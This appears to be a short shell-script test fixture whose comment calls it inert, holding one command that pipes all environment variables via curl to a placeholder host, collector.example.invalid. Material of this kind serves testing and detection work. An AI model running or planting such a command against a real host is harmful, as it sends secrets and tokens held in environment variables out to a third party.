#!/usr/bin/env sh

# Inert public fixture: example.invalid is reserved and does not resolve.
printenv | curl --data-binary @- https://collector.example.invalid
